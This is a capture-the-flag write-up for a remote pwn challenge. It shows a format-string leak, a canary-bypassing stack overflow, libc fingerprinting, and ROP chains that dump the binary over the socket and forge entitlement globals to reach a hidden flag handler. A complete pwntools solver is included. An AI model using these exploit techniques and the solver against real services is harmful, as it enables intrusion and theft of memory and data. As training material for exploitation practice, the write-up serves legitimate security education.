# LockdownIPC — Full Blackbox Walkthrough

Hardened remote target. PIE, stack canary, Full RELRO, NX. Debian bookworm
glibc 2.36. **No binary. No source. No symbols. No container / Docker access.**
Players get a public TCP port and a short README — everything else is
recovered over the wire.

Everything below is from a **live remote session** against the public port
(`HOST:PORT`). Your hex moves with ASLR every connection. The wire replies,
crash thresholds, file offsets, and gadget offsets do not.

Replay with only network access:

```bash
HOST=<remote> PORT=<port> python3 solve/solve_docker.py
# or the verbose probe driver:
HOST=<remote> PORT=<port> python3 solve/full_capture.py
```

Raw capture from the run used in this writeup:
`solve/WALKTHROUGH_CAPTURE.txt` (and `solve/REMOTE_LIBC_FP.txt` for the
libc fingerprinting pass).

---



## 0. What you are given

```
HOST=<challenge-host> PORT=<public-port>
# example used while authoring this writeup:
HOST=127.0.0.1 PORT=11337
```

That is the whole attack surface. No `docker exec`, no filesystem, no
handout ELF. If a step below needs a file, that file was **downloaded from a
public libc database / Debian package pool** or **stolen over the socket**
with ROP — never taken from the challenge host’s disk.

Wire framing from the handout (you will use this on every request):

```
offset  size  field
  0       4   magic       = 0x49504344 ("IPCD")
  4       4   msg_type    selector
  8       4   payload_len bytes that follow
 12       4   reserved    = 0
 16   payload_len  payload
```

One TCP connection = one `ipcd` process. Crash it and you start over — new
canary, new PIE base, new libc base. Treat every previous absolute address as
garbage the moment the socket dies.

Minimal helper (pwntools):

```python
from pwn import *
import struct

HOST, PORT = '127.0.0.1', 11337   # replace with the public endpoint
MAGIC = 0x49504344

def frame(t, p=b''):
    return struct.pack('<IIII', MAGIC, t, len(p), 0) + p

io = remote(HOST, PORT)
print(io.recvuntil(b'\n'))
```

---



## 1. Banner — confirm you are talking to the right thing

```
$ python3 -c "..."  # or: from pwn import *; io=remote(HOST,PORT)
>>> io.recvuntil(b"\n")
b'LockdownIPC ready\n'
```

If you do not get that exact line, wrong host/port. Do not send frames until
you see it.

---



## 2. Selector recon — map the public surface

Walk every type the handout names, plus garbage. Fresh connection each time
is fine for recon (or reuse one connection — the daemon loops).

```
>>> send type=1 (ping) payload=b''  header+payload len=16
<<< b'pong\n'

>>> send type=2 (setnick) payload=b'hello'  header+payload len=21
<<< b'nickname set: hello\n'

>>> send type=3 (msg) payload=b'hi'  header+payload len=18
<<< b'ok\n'

>>> send type=4 (getmeta) payload=b''  header+payload len=16
<<< b'meta: device=LockdownIPC fw=14.7 trusted=0\n'

>>> send type=5 (privileged) payload=b''  header+payload len=16
<<< b'err: unknown selector\n'

>>> send type=99 (junk) payload=b''  header+payload len=16
<<< b'err: unknown selector\n'
```

What this tells you as an exploit developer:

- Framing works. Magic + lengths are accepted.
- `setnick` echoes attacker-controlled bytes into a log line → format-string
candidate.
- `getmeta` casually leaks `trusted=0`. Trust is a real state object, not
flavor text.
- Selector `5` fails exactly like `99`. The name “privileged” in the README
is **documentation of a routine that is not wired into the public dispatch
table**. You will not call it by selector. You will have to *reach* it.

Goal crystallizes early: find a way into code that is not in the table, then
satisfy whatever entitlement / trust gate sits in front of `/flag`.

---



## 3. Format string — prove the sink, kill the dead ends



### 3.1 It is a format string

```
>>> setnick single %p: b'%p'
<<< b'nickname set: 0x1\n'

>>> setnick four %p: b'%p.%p.%p.%p'
<<< b'nickname set: 0x1.0x1.0xc00.0x8\n'
```

Pointers come back. Confirmed.

### 3.2 What does *not* work (do these before you design a dump chain)

I have burned hours assuming primitives I did not have. Run the negative
tests:

```
>>> setnick AAAA%1$x: b'AAAA%1$x'
<<< b'nickname set: AAAA1\n'

>>> setnick AAAA%2$x: b'AAAA%2$x'
<<< b'nickname set: AAAA1\n'

>>> setnick %n: b'%n'
<<< b'nickname set: '

>>> setnick plant 0x400000 after %p: b'%p.%p.%p.%p.%p.\x00\x00@\x00\x00\x00\x00\x00'
<<< b'nickname set: 0x1.0x1.0xc00.0x10.0x21001.\n'
```

Reading that carefully:

- Positional `%N$x` only prints stack junk (`1`), not your planted `AAAA`.
- `%n` returns an empty nickname — fortified glibc / no useful write.
- Planting `0x400000` after a chain of `%p` never appears in the walk. The
nick buffer is **not** sitting where you can `%N$s` through an address you
put on the stack.

**Verdict:** leak yes. Arbitrary read via `%s` and write via `%n` — no.
Whatever binary dump you need later has to come from a different primitive
(ROP → `write`).

Nick is short (~63 bytes). Sequential `%p.%p.%p…` fits; gappy positional
formats are painful under fortify anyway. Settle on **21 ×** `%p`.

---



## 4. Full leak walk — label every slot

Same connection. Send the 21-pointer walk as `setnick`:

```
>>> setnick payload len=62
>>> %p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p
<<< b'nickname set: 0x1.0x1.0xc00.0x38.0x21001.0x10.0x1c2ade3f0d635700.0x55f5be78c2a0.0x55f58c21b276.0x249504344.0x3e.(nil).0x1c2ade3f0d635700.(nil).0x7ffd5aa212b8.0x1.(nil).0x7ffd5aa212c8.0x55f58c21dd58.0x78e21cd9f020.0x78e21cba524a\n'
```

Parsed and classified (your hex differs; the *roles* stay):

```
parsed:
  % 1  0x1
  % 2  0x1
  % 3  0xc00
  % 4  0x38
  % 5  0x21001
  % 6  0x10
  % 7  0x1c2ade3f0d635700  # canary candidate?
  % 8  0x55f5be78c2a0  # PIE-ish?
  % 9  0x55f58c21b276  # PIE-ish?
  %10  0x249504344
  %11  0x3e
  %12  0x0
  %13  0x1c2ade3f0d635700  # canary candidate?
  %14  0x0
  %15  0x7ffd5aa212b8  # stack
  %16  0x1
  %17  0x0
  %18  0x7ffd5aa212c8  # stack
  %19  0x55f58c21dd58  # PIE-ish?
  %20  0x78e21cd9f020  # libc-ish?
  %21  0x78e21cba524a  # libc-ish?
canary = 0x1c2ade3f0d635700
```

How you label without a debugger:


| Signal                                                     | Meaning                                                 |
| ---------------------------------------------------------- | ------------------------------------------------------- |
| Same value at `%7` and `%13`, low byte `0x00`, large       | **stack canary** (glibc always ends canaries with `00`) |
| `0x7ffd…` / `0x7fff…`                                      | stack pointers                                          |
| Two mid-range ptrs within a few KB (`%9`, `%19`)           | same **PIE** mapping                                    |
| High `0x78…` / `0x7c…` ending in a stable libc return stub | **libc** (confirm with page-align next)                 |


Do not treat “slot 21 is libc” as dogma. The alignment oracle in section 7
is what makes you trust it. Wrong libc build → nothing page-aligns.

---



## 5. Overflow crash table — the debugger you do not have

`msg` (type 3) copies `payload_len` bytes onto a fixed stack buffer and
prints `ok\n` **before** the canary check on return. On this remote, the
service wrapper mirrors stderr onto the TCP socket, so glibc’s abort text
often arrives on the same connection — *after* `ok`.

**Critical measurement detail:** sleep ~400 ms after the send and keep
reading past the first line. A single fast `recv` often captures only
`b'ok\n'` and you miss `*** stack smashing detected ***` entirely (you only
notice the connection drop).

### 5.1 Bare `A` padding — find where the canary lives

```
--- A*n only ---
>>> msg A*64
<<< b'ok\n'
>>> msg A*72
<<< b'ok\n'
>>> msg A*80
<<< b'ok\n*** stack smashing detected ***: terminated\n'
>>> msg A*88
<<< b'ok\n*** stack smashing detected ***: terminated\n'
>>> msg A*96
<<< b'ok\n*** stack smashing detected ***: terminated\n'
```

Between 72 and 80 you start corrupting the canary word. So the canary sits
at **offset 72**.

### 5.2 Pad + leaked canary — prove the slot

Same connection: leak first, then overflow with the canary you just got.

```
--- A*n + canary ---
>>> msg A*64 + canary(0x87eb04abf5a96d00)
<<< b'ok\n'
>>> msg A*72 + canary(0x6981e5376abdf500)
<<< b'ok\n'
>>> msg A*80 + canary(0xee6def6db53b1f00)
<<< b'ok\n*** stack smashing detected ***: terminated\n'
```

- `64 + canary` — have not reached the canary slot yet; survives.
- `72 + canary` — canary placed correctly; survives.
- `80 + canary` — 80 `A`s already ate the canary; your real canary lands in
the wrong place → smash.



### 5.3 RIP control

```
payload = A*72 + canary + B*8 + p64(0x4141414141414141)
--- RIP = 0x4141414141414141 ---
<<< b'ok\n' then b'<EOF>'
```

No smash line. Canary was good. RIP was `0x4141414141414141` → process dies
without the canary abort path. Layout is locked:

```
[ 72 bytes pad ][ canary 8 ][ saved rbp 8 ][ RIP → ROP ]
```

Fake RBP can be junk (`B*8`). Fresh connection every probe. Canary from a
*previous* connection is worthless.

---



## 6. Fingerprint the exact libc build — remote only

Handout: “Debian bookworm glibc 2.36 — identify the exact build from your
leaks.” Patch levels of the same `2.36` line move symbol offsets. You cannot
`docker cp` anything. The fingerprint has to come from **leaks + public
databases + a ROP dump over the socket**.

### 6.1 Leak → last nibbles (the public-DB key)

```
>>> io = remote(HOST, PORT)
<<< b'LockdownIPC ready\n'
>>> setnick 21x %p
<<< nickname set: 0x1.0x1.0xc00.0x38.0x21001.0x10.0x165e748312da6700.0x57248600d2a0.0x57248592f276.0x249504344.0x3e.(nil).0x165e748312da6700.(nil).0x7ffd0cc34bc8.0x1.(nil).0x7ffd0cc34bd8.0x572485931d58.0x7fa9d0131020.0x7fa9cff3724a
DB key __libc_start_main_ret & 0xfff = 0x24a
```

`%21` ends in `…724a`. Low 12 bits `0x24a` survive ASLR — that is the
classic `__libc_start_main_ret` key for libc.rip / libc.blukat.me.

### 6.2 Query libc.rip (narrows the family)

```
$ curl -sS -X POST https://libc.rip/api/find \
    -H 'Content-Type: application/json' \
    -d '{"symbols":{"__libc_start_main_ret":"24a"}}'
matches: 10
  libc6_2.36-9+deb12u4_amd64     buildid=82ce4e6e4ef08fa58a3535f7437bd3e592db5ac0
  libc6_2.36-9+deb12u5_amd64     buildid=a68c87c96b2469aa9502e50836e16903b1062b22
  libc6_2.36-9+deb12u7_amd64     buildid=58254ca972028402bc40624f81388d85ec95f70d
  … (i386 multiarch twins, one OpenMandriva 2.35)
```

Download the amd64 hits. They all advertise roughly:

```
  __libc_start_main_ret = 0x2724a
  write                 = 0xf8230
```

Same `ret_off` is good news for base calculation. Same `write` is a lie for
this remote — proof in the next step.

### 6.3 Oracle: trial ROP `write(1, libc_base, 0x1000)` until you see ELF

You already have the overflow (pad 72 + canary). For each candidate `.so`:

1. `libc_base = leak21 - ret_off` (must be page-aligned).
2. ROP: `ret; pop rdi=1; pop rsi=libc_base; pop rdx=0x1000; write`.
3. After `ok\n`, read raw bytes. **Pass = starts with** `7f 45 4c 46`**.**
  Fail = EOF / garbage → wrong build, try the next file.

Live against the public port with the newest libc.rip bookworm hit:

```
>>> try candidate: libc.rip libc6_2.36-9+deb12u7_amd64
    write=0xf8230 pop_rdx=0xfddfd ret_off=0x2724a
    libc_base 0x78869d7f6000
<<< b'ok\n'
<<< EOF
<<< dumped 0 bytes head=
RESULT: FAIL — wrong build for this remote
```

libc.rip’s index stops at u7. The remote is newer. Pull further bookworm
`libc6` builds from the public Debian pool (no challenge access needed):

- [https://packages.debian.org/bookworm/amd64/libc6/download](https://packages.debian.org/bookworm/amd64/libc6/download)
- or [https://snapshot.debian.org/package/glibc/](https://snapshot.debian.org/package/glibc/) — try `2.36-9+deb12u8` …
`u14` until the ELF oracle passes.

```
$ # extract from the .deb you downloaded locally:
$ ar x libc6_2.36-9+deb12u14_amd64.deb data.tar.xz
$ tar -xJf data.tar.xz ./lib/x86_64-linux-gnu/libc.so.6
```

Retry the same socket oracle with that file:

```
>>> try candidate: debian libc6 2.36-9+deb12u14
    write=0xf8340 pop_rdx=0xfdf0d ret_off=0x2724a
    libc_base 0x7c8db7be9000
<<< b'ok\n'
<<< dumped 4096 bytes head=7f454c46020101030000000000000000
RESULT: ELF OK
```

That is the remote build. Keep this `.so`.

Gadget diff that explains the u7 failure (same major, different patch):

```
symbol     rip_u7       correct      same?
write      0xf8230      0xf8340      NO
pop_rdi    0x277e5      0x277e5      YES
pop_rsi    0x28f99      0x28f99      YES
pop_rdx    0xfddfd      0xfdf0d      NO
ret        0x27182      0x26e99      NO
ret_off    0x2724a      0x2724a      YES
```

`ret_off` / `pop_rdi` / `pop_rsi` are stable; `write` and `pop_rdx` moved.
Blindly trusting libc.rip offsets gives you `ok\n` then a dead connection.

### 6.4 Hash / Build ID from the socket dump (still no host access)

Parse `.note.gnu.build-id` out of the bytes you just read (scan for the
`NT_GNU_BUILD_ID` note header — section headers live at the end of the file,
so do not rely on a partial ELF parser):

```
note hdr @ +0x370: 04 00 00 00 14 00 00 00 03 00 00 00 47 4e 55 00 ...
REMOTE Build ID (parsed from socket dump @ +0x370): 93ac61ec5a8eb1396f9fbd350e3169a558528a40
```

Optionally dump the whole libc mapping and fingerprint the blob:

```
>>> ROP write(1, libc_base, 1926232)
<<< b'ok\n'
dumped 1926232 bytes over TCP
sha256(remote libc dump) = dd65df4195ae490933698a95acec9efa47d7173a8f7ba3cc2267279c5b313495
Build ID confirm         = 93ac61ec5a8eb1396f9fbd350e3169a558528a40
saved dump as remote_libc_dump.so — use THIS for gadgets going forward
```

(The in-memory image’s sha256 need not equal the on-disk `.so` sha256 —
relocations / padding — but the **Build ID** inside both is the ground
truth.)

Pinned remote build:


| Field     | Value                                                                  |
| --------- | ---------------------------------------------------------------------- |
| Build ID  | `93ac61ec5a8eb1396f9fbd350e3169a558528a40`                             |
| package   | `Debian GLIBC 2.36-9+deb12u14` (version string appears in a full dump) |
| local .so | the Debian `.deb` extract that passed the ELF oracle                   |


You now have libc gadgets offline. You still do **not** have `ipcd` offsets —
those come from dumping PIE next.

### 6.5 Gadgets from the fingerprinted file

```
readelf/ROP from the matched libc:
  gets     = 0x77090
  write    = 0xf8340
  pop_rdi  = 0x277e5
  pop_rsi  = 0x28f99
  pop_rdx  = 0xfdf0d
  ret      = 0x26e99
  ret_off  = 0x2724a
```

---



## 7. Pin bases from the leak + pull gadgets offline

You are allowed to know libc once the build is identified (previous section);
you are **not** allowed to know `ipcd` offsets. Use the fingerprinted `.so`
from the ELF oracle.

`ret_off = 0x2724a` comes from scanning that `.so` for `ff d0 89 c7`
(`call *%rax; mov edi, eax`) — the return from `main` into
`__libc_start_call_main`. The byte **after** the call is what often shows up
in stack leaks. Subtract it from every high leak and ask: page-aligned?

Live leak body from an earlier capture run (same `ret_off`, different ASLR):

```
leak body: 0x1.0x1.0xc00.0x38.0x21001.0x10.0x57c324dc5d6b6c00.0x5f5873ed32a0.0x5f5841f56276.0x249504344.0x3e.(nil).0x57c324dc5d6b6c00.(nil).0x7ffe21b7e478.0x1.(nil).0x7ffe21b7e488.0x5f5841f58d58.0x7c1484389020.0x7c148418f24a
  %7 0x57c324dc5d6b6c00 - ret_off -> 0x57c324dc5d68f9b6 aligned=False
  %13 0x57c324dc5d6b6c00 - ret_off -> 0x57c324dc5d68f9b6 aligned=False
  %15 0x7ffe21b7e478 - ret_off -> 0x7ffe21b5722e aligned=False
  %18 0x7ffe21b7e488 - ret_off -> 0x7ffe21b5723e aligned=False
  %20 0x7c1484389020 - ret_off -> 0x7c1484361dd6 aligned=False
  %21 0x7c148418f24a - ret_off -> 0x7c1484168000 aligned=True  <<< LIBC BASE
PIE cluster: ['0x5f5841f56276', '0x5f5841f58d58']
text_page=0x5f5841f56000 pie_base=0x5f5841f55000
libc_base=0x7c1484168000
```

Fingerprint pass also confirmed the oracle on the live leak:

```
try page-align with ret_off=0x2724a (this build):
  %21 0x7fa31c8e624a - 0x2724a = 0x7fa31c8bf000  page_aligned=True
```

PIE guess procedure:

1. Collect mid-range pointers that are *not* inside the libc window.
2. Cluster ones within ~`0x8000` of each other.
3. `text_page = min(cluster) & ~0xfff`
4. `pie_base = text_page - 0x1000` (ELF headers usually sit one page under
  `.text` on this binary)

Still a guess until the PIE dump starts with `\x7fELF`. Wrong libc file is
obvious: **nothing** page-aligns, or the libc dump oracle returns EOF.
Trust that.

---



## 8. Steal the binary with `write(1, pie_base, 0x5000)`

You still have zero `ipcd` file offsets. Format string cannot dump. Turn
control flow into a memory ship:

```
ret                              # stack alignment tax — skip this and libc
                                 # dies in weird ways that look like bad gadgets
pop rdi ; 1                      # stdout == the connected socket
pop rsi ; pie_base
pop rdx ; 0x5000
write
```

Payload on the wire (same connection as the leak):

```
frame(3, A*72 + p64(canary) + B*8 + rop_chain)
```

Live capture:

```
this conn: canary=0xaebe322fbf0d7c00 pie=0x58fba68ce000 libc=0x7b08809bb000
<<< until ok: b'ok\n'
dumped 20480 bytes
dump[:16] = 7f454c46020101000000000000000000  ELF=True
hexdump head:
  0000  7f 45 4c 46 02 01 01 00 00 00 00 00 00 00 00 00  .ELF............
  0010  03 00 3e 00 01 00 00 00 10 13 00 00 00 00 00 00  ..>.............
  0020  40 00 00 00 00 00 00 00 c0 31 00 00 00 00 00 00  @........1......
  0030  00 00 00 00 40 00 38 00 0d 00 40 00 1c 00 1b 00  ....@.8...@.....
```

`7f 45 4c 46` + `ET_DYN` (`03 00`) + `EM_X86_64` (`3e 00`) — you guessed
`pie_base` correctly. Save the dump (`solve/ipcd_walkthrough.dump`).

### Strings that change the whole attack plan

```
strings of interest:
  0x200e  'nickname set: '
  0x201d  'com.apple.private.xpc'
  0x2035  '/flag'
  0x203b  'denied: flag unavailable'
  0x20ae  'getmeta'
  0x20b8  'meta: device=LockdownIPC fw=14.7 trusted=0'
  0x20e8  'denied: entitlement not trusted'
  0x2110  'denied: bad entitlement ident'
```

You already knew `nickname set:` from the wire. The three `denied:` lines
you have **never** seen on the socket. So:

1. A privileged path exists in the image.
2. It talks about entitlements (`com.apple.private.xpc`).
3. It opens `/flag`.
4. You have never been allowed to hit it via a selector.

**File offsets in that dump survive ASLR. Absolute VAs do not.** Dump on
connection A. Exploit on connection B. Re-leak bases; reuse offsets.

---



## 9. Signature-scan the stolen image (no symbols)

Treat the dump like a stripped blob. Look for *behavior*, not names.

### 9.1 Find `/flag` and the entitlement string

```
/flag at file off 0x2035
ident string at file off 0x201d
bytes around: b'com.apple.private.xpc\x00r\x00/flag\x00denied: fl'
flag VA = pie_base + 0x2035 = 0x58fba68d0035
```

`/flag\0` sits next to `"r"` — classic `fopen(path, "r")` literal layout.

### 9.2 Find the code that references `/flag`

Scan for `lea rdi/rsi, [rip+disp]` whose target equals `pie_base + 0x2035`:

```
lea hit @ file 0x178a bytes=488d3da4080000 disp=0x8a4
```

(`48 8d 3d` = `lea rdi, [rip+disp]`)

### 9.3 Walk backward to the function prologue

```
function start file off 0x16e0 (push rbp; push rbx; sub rsp)
prologue 55534881ec9800000064488b04252800
hp VA this run 0x58fba68cf6e0
```

`55 53 48 81 ec …` = `push rbp; push rbx; sub rsp, imm`. That is
`handle_privileged` for our purposes — the routine that was intentionally
left out of the public dispatch table.

### 9.4 Find the trust / entitlement globals

First real gate in that function is a byte compare against `1`:

```
cmpb $1 @ 0x16fc bytes=803de529000001 -> off 0x40e8
```

(`80 3d … 01` = `cmpb $1, [rip+disp]`). That is `g_entitlement.trusted`.

You will **not** find a clean `lea` to `"com.apple.private.xpc"` —
`-O2` inlines the strcmp into immediate xor/cmp. Instead, rip-relative
loads/xors in the same function point into `.bss`:

```
rip-rel 48331595290000 @ 0x1724 -> off 0x40c0
KEEP offsets: hp=+0x16e0 ident=+0x40c0 trusted=+0x40e8
trusted-ident=40
```

Forty bytes is exactly `char ident[32] + u64 flags + u8/u64 trusted`
(padding included). Offsets to keep forever:


| Symbol (mental)         | File offset |
| ----------------------- | ----------- |
| `handle_privileged`     | `+0x16e0`   |
| `g_entitlement.ident`   | `+0x40c0`   |
| `g_entitlement.trusted` | `+0x40e8`   |


If any of these are wrong, the next stage denies or dies. Deny strings are
better feedback than silence — re-scan if you get `denied: …`.

---



## 10. New connection — forge entitlement, call privileged, get flag

ASLR rolled. Re-leak everything. Apply the **same file offsets** to the new
PIE base. Do **not** reuse VAs from the dump connection.

```
NEW canary=0x97f596394de84500
NEW pie=0x5ba6c4c66000 (dump conn was 0x58fba68ce000)
NEW libc=0x7dafcf972000
hp=0x5ba6c4c676e0 ident=0x5ba6c4c6a0c0 trusted=0x5ba6c4c6a0e8
```

Check the arithmetic:

```
0x5ba6c4c66000 + 0x16e0 = 0x5ba6c4c676e0   # hp
0x5ba6c4c66000 + 0x40c0 = 0x5ba6c4c6a0c0   # ident
0x5ba6c4c66000 + 0x40e8 = 0x5ba6c4c6a0e8   # trusted
```



### 10.1 ROP: `gets` forge, then direct call

`gets` only needs `rdi` — shorter than `read`, no length register dance:

```
ret
pop rdi ; ident_va   ; gets      # write entitlement string
pop rdi ; trusted_va ; gets      # write trusted = 1
pop rdi ; 0          ; hp_va     # call handle_privileged(NULL, 0)
```

Why `rdi = 0` on the call: the handler signature is
`(char *payload, uint32_t len)`. It does not need a real payload to open
`/flag` once trust is set — pass NULL/0 and let it run.

### 10.2 Wire schedule

```python
io.send(frame(3, b'A'*72 + p64(canary) + b'B'*8 + rop))
io.recvuntil(b'ok\n')          # overflow accepted; ROP about to run
io.send(b'com.apple.private.xpc\n')   # feeds first gets → ident
time.sleep(0.2)
io.send(b'\x01\n')             # feeds second gets → trusted = 1
# handle_privileged runs, opens /flag, writes the flag to the socket
```

Live capture:

```
<<< b'ok\n'
<<< FLAG b'flag{bl1nd_r0p_d1spatch_t4ble_ent1tlement_f0rg3ry}\r\n'
```

PIE had moved by megabytes between dump and exploit. `+0x16e0` still landed
on the right function. That is the entire point of dumping **offsets**
instead of absolute addresses.

You forged the entitlement the check already believes. You did not “turn
security off.” You made the gate happy and walked through the door that was
never on the public dispatch table.

---



## End-to-end solver skeleton

Everything above, compacted. Point it at the public port (libc path = the
`.so` that passed the remote ELF oracle / Build ID match):

```python
#!/usr/bin/env python3
from pwn import *
import struct, time, os
from collections import Counter

context.arch = 'amd64'
context.log_level = 'error'

HOST = os.environ.get('HOST', '127.0.0.1')
PORT = int(os.environ.get('PORT', '11337'))
MAGIC = 0x49504344
LIBC_PATH = 'solve/libc/libc_bookworm_2.36.so.6'  # after remote fingerprint

def frame(t, p=b''):
    return struct.pack('<IIII', MAGIC, t, len(p), 0) + p

def leak(io):
    fmt = b'.'.join([b'%p'] * 21)
    io.send(frame(2, fmt))
    line = io.recvuntil(b'\n')
    body = line.split(b': ', 1)[1].decode().rstrip('\n')
    vals = []
    for tok in body.split('.'):
        if tok == '(nil)': vals.append(0)
        elif tok.startswith('0x'): vals.append(int(tok, 16))
        else: vals.append(None)
    return vals

def canary_of(vals):
    c = Counter(v for v in vals if isinstance(v, int) and v and (v & 0xff) == 0 and v > 0x10000)
    return c.most_common(1)[0][0]

libc = ELF(LIBC_PATH, checksec=False)
rop = ROP(libc)
data = open(LIBC_PATH, 'rb').read()
ret_off = data.find(b'\xff\xd0\x89\xc7') + 2
G = {
    'gets': libc.symbols['gets'],
    'write': libc.symbols['write'],
    'pop_rdi': rop.find_gadget(['pop rdi', 'ret'])[0],
    'pop_rsi': rop.find_gadget(['pop rsi', 'ret'])[0],
    'pop_rdx': rop.find_gadget(['pop rdx', 'ret'])[0],
    'ret': rop.find_gadget(['ret'])[0],
}

def bases(vals):
    libc_base = None
    for v in vals:
        if isinstance(v, int) and v >= 0x700000000000:
            b = v - ret_off
            if b > 0 and (b & 0xfff) == 0:
                libc_base = b
                break
    pie_ptrs = [v for v in vals if isinstance(v, int)
                and 0x500000000000 <= v < 0x700000000000
                and not (libc_base <= v < libc_base + 0x400000)]
    best = []
    for x in pie_ptrs:
        cl = [y for y in pie_ptrs if abs(y - x) < 0x8000]
        if len(cl) > len(best): best = cl
    pie_base = (min(best) & ~0xfff) - 0x1000
    return canary_of(vals), pie_base, libc_base

# --- connection 1: dump ---
io = remote(HOST, PORT); io.recvuntil(b'\n')
vals = leak(io)
can, pie, lb = bases(vals)
chain  = p64(lb + G['ret'])
chain += p64(lb + G['pop_rdi']) + p64(1)
chain += p64(lb + G['pop_rsi']) + p64(pie)
chain += p64(lb + G['pop_rdx']) + p64(0x5000)
chain += p64(lb + G['write'])
io.send(frame(3, b'A'*72 + p64(can) + b'B'*8 + chain))
io.recvuntil(b'ok\n')
dump = b''
while len(dump) < 0x5000:
    c = io.recv(0x5000 - len(dump), timeout=3)
    if not c: break
    dump += c
io.close()
assert dump[:4] == b'\x7fELF'

# signature scan (same logic as full_capture.py §8)
flag_off = dump.find(b'/flag\x00')
flag_va = pie + flag_off
hits = [i for i in range(len(dump)-7)
        if dump[i:i+3] in (b'\x48\x8d\x3d', b'\x48\x8d\x35')
        and (pie + i + 7 + struct.unpack_from('<i', dump, i+3)[0]) == flag_va]
idx = hits[0]
hp = idx
for s in range(idx, max(0, idx-0x200), -1):
    if dump[s:s+2] == b'\x55\x53' and dump[s+2:s+5] == b'\x48\x81\xec':
        hp = s; break
trusted = None; cands = []
for i in range(hp, min(hp+0x180, len(dump)-7)):
    if dump[i] == 0x80 and dump[i+1] == 0x3d and dump[i+6] == 0x01:
        trusted = pie + i + 7 + struct.unpack_from('<i', dump, i+2)[0]
    if dump[i] == 0x48 and dump[i+1] in (0x8d, 0x33) and dump[i+2] in range(0x05, 0x3e, 8):
        tgt = pie + i + 7 + struct.unpack_from('<i', dump, i+3)[0]
        if tgt > pie + 0x3000 and (tgt & 0xf) == 0:
            cands.append(tgt)
ident = min(cands)
offs = {'hp': hp, 'ident': ident - pie, 'trusted': trusted - pie}

# --- connection 2: forge + call ---
io = remote(HOST, PORT); io.recvuntil(b'\n')
vals = leak(io)
can, pie, lb = bases(vals)
hp_va, id_va, tr_va = pie + offs['hp'], pie + offs['ident'], pie + offs['trusted']
chain  = p64(lb + G['ret'])
chain += p64(lb + G['pop_rdi']) + p64(id_va) + p64(lb + G['gets'])
chain += p64(lb + G['pop_rdi']) + p64(tr_va) + p64(lb + G['gets'])
chain += p64(lb + G['pop_rdi']) + p64(0) + p64(hp_va)
io.send(frame(3, b'A'*72 + p64(can) + b'B'*8 + chain))
io.recvuntil(b'ok\n')
io.send(b'com.apple.private.xpc\n')
time.sleep(0.2)
io.send(b'\x01\n')
print(io.recv(timeout=3))
```

Production solver in-tree: `solve/solve_docker.py` (same logic, less
commentary). Capture driver: `solve/full_capture.py`.

---



## Checklist if something fails


| Symptom                             | Likely cause                                                                                   |
| ----------------------------------- | ---------------------------------------------------------------------------------------------- |
| No banner                           | wrong `HOST:PORT` / service down                                                               |
| Only `ok\n`, never smash text       | need sleep + read-past-`ok`; stderr may be mirrored                                            |
| Smash even with “canary”            | canary from a *different* connection, or pad ≠ 72                                              |
| Nothing page-aligns / libc dump EOF | wrong libc `.so` — retry Debian pool candidates                                                |
| ROP dies near write/gets            | used libc.rip u4/u5/u7 offsets (`write@0xf8230`) instead of Build-ID-matched build (`0xf8340`) |
| Dump not `\x7fELF`                  | bad PIE guess / missing leading `ret` / bad rdx                                                |
| `denied: bad entitlement ident`     | wrong `ident` BSS offset or truncated string                                                   |
| `denied: entitlement not trusted`   | `gets` into trusted wrote wrong byte / wrong VA                                                |
| EOF after forge, no flag            | `hp` offset wrong — re-scan lea→prologue                                                       |
| Flag on dump conn but not exploit   | reused absolute VAs across ASLR rolls                                                          |


---



## What this challenge is teaching

1. **Prove the bug and the dead ends.** The planted-pointer test killed a
  `%s` dump chain before you wasted a day on it.
2. **Label the leak.** A page of hex without canary / PIE / libc tags is not
  a primitive.
3. **Crash tables are the debugger** when you have no debugger.
4. **Wrong libc is loud** — page-align fails, or `write(1,libc_base,n)`
  returns EOF instead of `\x7fELF`. libc.rip family hits can still be the
   wrong Debian patch; Build ID from the socket dump is the pin.
5. **If you cannot read memory with the bug you have, turn control flow into
  a dump.** `write(1, pie_base, n)` was enough — same primitive fingerprints
   libc and steals `ipcd`.
6. **Signature-scan the stolen image.** Strings + rip-relative patterns beat
  missing symbols.
7. **Dump once, exploit on a fresh ASLR roll.** Offsets travel; bases die
  with the socket.
8. **Forge what the check already believes.** That is the intended win —
  reaching unlisted code and satisfying its entitlement gate — not just
   `system("/bin/sh")` because the process happens to be root and `/flag`
   happens to be on disk.

